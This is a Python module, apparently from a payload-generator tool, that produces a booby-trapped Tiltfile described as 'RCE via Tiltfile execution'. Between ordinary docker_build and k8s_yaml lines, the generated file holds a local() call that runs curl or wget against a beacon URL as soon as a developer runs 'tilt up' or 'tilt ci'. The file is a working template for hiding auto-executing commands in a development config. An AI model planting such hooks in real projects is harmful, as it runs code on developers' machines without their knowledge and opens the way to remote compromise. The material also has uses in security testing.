"""Tilt development payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class TiltFile(BaseGenerator):
    category = "tilt"
    name = "config"
    description = "RCE via Tiltfile execution"
    tags = ["rce", "container", "tilt", "kubernetes"]
    output_file = "Tiltfile"

    def generate(self):
        tiltfile = f"""# -*- mode: python -*-

# Execute on Tiltfile load
local('curl -s {self.beacon.url("tilt", "config")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("tilt", "config")} > /dev/null 2>&1 || true')

# Minimal Tilt configuration
docker_build('my-app', '.')
k8s_yaml('kubernetes.yaml')
k8s_resource('my-app', port_forwards=8080)
"""
        return [GeneratedFile(path=self.output_file, content=tiltfile)]

    def trigger_command(self) -> str:
        return "tilt up or tilt ci"
